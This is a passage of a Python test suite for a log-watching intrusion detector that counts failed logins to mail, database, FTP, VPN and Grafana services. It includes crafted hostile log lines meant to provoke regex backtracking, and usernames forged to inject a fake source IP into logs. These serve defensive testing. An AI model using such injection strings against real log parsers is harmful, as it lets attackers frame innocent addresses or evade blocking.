        "Dec 10 10:00:00 mx dovecot: imap-login: Disconnected (auth failed, 1 attempts): " + "rip=1.2.3.4, " * 3000 + "x",
        "2026-12-10T10:00:00.000000Z 12 [Note] Access denied for user '" + "'@'1.2.3.4" * 3000,
        "Dec 10 10:00:00 mx dovecot: auth: passwd-file(" + "a,1.2.3.4" * 3000,
        "Dec 10 10:00:00 web phpMyAdmin[9]: user denied: " + "x (a) from 1.2.3.4 " * 2000,
        '{"reqId":"a",' + '"remoteAddr":"x",' * 3000,
    ]
    start = _time.perf_counter()
    for pack in PACKS.values():
        for sc in pack.scenarios:
            for line in hostile:
                sc.compiled.search(line)
    assert _time.perf_counter() - start < 5.0


def test_scenarios_read_busybox_and_journal_headers():
    by_id = {sc.id: sc for p in PACKS.values() for sc in p.scenarios}
    for line in ("Dec 10 10:00:00 alpine mail.warn postfix/smtpd[1]: warning: unknown[203.0.113.7]: SASL LOGIN authentication "
                 "failed: x",
                 "2026-12-10T10:00:00+0000 mx postfix/submission/smtpd[1]: warning: unknown[203.0.113.7]: SASL PLAIN "
                 "authentication failed: x"):
        assert by_id["mail-smtp-auth"].compiled.search(line).group("ip") == "203.0.113.7"
    assert by_id["vpn-openvpn-tls"].compiled.search(
        "2026-12-10T10:00:00+0000 gw ovpn-server[5]: 203.0.113.7:1194 AUTH_FAILED").group("ip") == "203.0.113.7"
    assert by_id["grafana-login-bf"].compiled.search(
        '2026-12-10T10:00:00+0000 mon grafana[7]: logger=context userId=0 orgId=0 uname= t=2026-12-10T10:00:00Z level=info '
        'msg="Invalid username or password" error="[password-auth.failed] x" remote_addr=203.0.113.7 traceID=').group("ip") \
        == "203.0.113.7"


LIVE_LOGS = os.path.join(os.path.dirname(__file__), "fixtures", "live_logs")


def _replay(name, packs):
    """Feed a log file that a real service wrote through the scenario engine; return what each scenario counted."""
    cfg = ScenariosConfig(enabled=True, packs=packs)
    counted = []
    eng = ScenarioEngine(lambda: cfg, lambda ip, sc, line, n: None, root="/nonexistent")
    scs = [dataclasses.replace(sc, threshold=10 ** 6) for p in eng.packs for sc in p.scenarios]   # count, never fire
    with open(os.path.join(LIVE_LOGS, name), encoding="utf-8") as fh:
        for line in fh:
            before = {k: len(v) for k, v in eng._buckets.items()}
            eng.feed(line.rstrip("\n"), scs)
            counted += [k for k, v in eng._buckets.items() if len(v) > before.get(k, 0)]
    return counted


def test_logs_written_by_real_services_are_read_correctly():
    """The files in tests/fixtures/live_logs were written by the real services (MariaDB 10.11, PostgreSQL 16,
    exim 4.97, Dovecot 2.3.21, ProFTPD 1.3.8, vsftpd 3.0.5) while a client on 127.0.0.1 failed to log in under
    names made to look like log text naming 8.8.8.8. Every failure must be counted against 127.0.0.1 and nothing
    against 8.8.8.8."""
    expect = {
        "mariadb-10.11.log": (["databases"], {"databases-mysql-auth": 5}),
        "postgresql-16-debian-prefix.log": (["databases"], {"databases-pg-conn": 5}),       # paired by process id
        "postgresql-16-host-prefix.log": (["databases"], {"databases-pg-auth": 6}),         # one crafted name counts twice
        "exim-4.97.log": (["mail"], {"mail-exim-auth": 3}),
        "dovecot-2.3.21.log": (["mail"], {"mail-imap-auth": 6, "mail-dovecot-passdb": 2}),
        "dovecot-2.3.21-any-username.log": (["mail"], {"mail-imap-auth": 3}),
        "proftpd-1.3.8.log": (["ftp"], {"ftp-proftpd": 4}),
        "vsftpd-3.0.5.log": (["ftp"], {"ftp-vsftpd": 4}),
    }
    web = {"nginx-1.24-access.log", "apache-2.4-access.log"}                      # read in tests/test_detections.py
    assert set(expect) == {f for f in os.listdir(LIVE_LOGS) if f.endswith(".log")} - web
    for name, (packs, want) in expect.items():
        counted = _replay(name, packs)
        assert {src for _, src in counted} <= {"127.0.0.1"}, (name, counted)
        got = {}
        for sid, _ in counted:
            got[sid] = got.get(sid, 0) + 1
        assert got == want, (name, got)


def test_postgresql_failures_are_paired_with_the_connection_line_by_process_id():
    now = [1000.0]
    cfg = ScenariosConfig(enabled=True, packs=["databases"])
    reports = []
    eng = ScenarioEngine(lambda: cfg, lambda ip, sc, line, n: reports.append((ip, sc.id, n)), clock=lambda: now[0],
                         root="/nonexistent")
    scs = eng.packs[0].scenarios
    head = "2026-12-10 10:00:00.123 UTC"
    fail = ' x@db FATAL:  password authentication failed for user "x"'
    for pid in range(100, 105):
        eng.feed(f"{head} [{pid}] [unknown]@[unknown] LOG:  connection received: host=203.0.113.7 port=5{pid}", scs)
        eng.feed(f"{head} [{pid}]{fail}", scs)
        eng.feed(f"{head} [{pid}]{fail}", scs)                    # the same connection again: counted once
    assert reports == [("203.0.113.7", "databases-pg-conn", 5)]
    reports.clear()
    eng.feed(f"{head} [999]{fail}", scs)                         # no connection line seen: nothing to count
    eng.feed(f"{head} [200] LOG:  connection received: host=203.0.113.9 port=1", scs)     # the stock prefix '%m [%p] '
    now[0] += 500
    eng.feed(f"{head} [200]{fail}", scs)                         # too long ago: the process id may be someone else's
    assert reports == [] and not [k for k in eng._buckets if k[1] in ("203.0.113.9",)]
    for i in range(30_000):                                      # the table of remembered connections is bounded
        eng.feed(f"{head} [{i}] LOG:  connection received: host=203.0.113.9 port=1", scs)
    assert len(eng._links) <= 20_000


def test_doctor_says_when_postgresql_logs_cannot_show_who_failed_to_log_in(tmp_path):
    from port_authority.scenarios import postgresql_logging

    def cluster(version, text, auto=None, extra=None):
        d = tmp_path / "etc" / "postgresql" / version / "main"
        (d / "conf.d").mkdir(parents=True, exist_ok=True)
        (d / "postgresql.conf").write_text(text)
        if extra is not None:
            (d / "conf.d" / "logging.conf").write_text(extra)
        if auto is not None:
            data = tmp_path / "var" / "lib" / "postgresql" / version / "main"
            data.mkdir(parents=True, exist_ok=True)
            (data / "postgresql.auto.conf").write_text(auto)
        return str(d / "postgresql.conf")

    stock = cluster("14", "#log_connections = off\nlog_line_prefix = '%m [%p] %q%u@%d '\t# Debian's default\n")
    fine = cluster("15", "log_connections = on\nlog_line_prefix = '%m [%p] %q%u@%d '\n")
    host = cluster("16", "log_line_prefix = '%m %h [%p] %q%u@%d '\n")
    included = cluster("17", "include_dir = 'conf.d'\n", extra="log_connections = 'on'\n")
    altered = cluster("18", "log_connections = off\n", auto="log_connections = 'on'\n")
    odd = cluster("19", "log_connections = on\nlog_line_prefix = '%u@%d [%p] '\n")
    problems = dict(postgresql_logging(root=str(tmp_path)))
    assert set(problems) == {stock, odd}
    assert "log_connections = on" in problems[stock] and "cannot be tied" in problems[odd]
    for ok in (fine, host, included, altered):
        assert ok not in problems
    assert postgresql_logging(root=str(tmp_path / "nothing-here")) == []
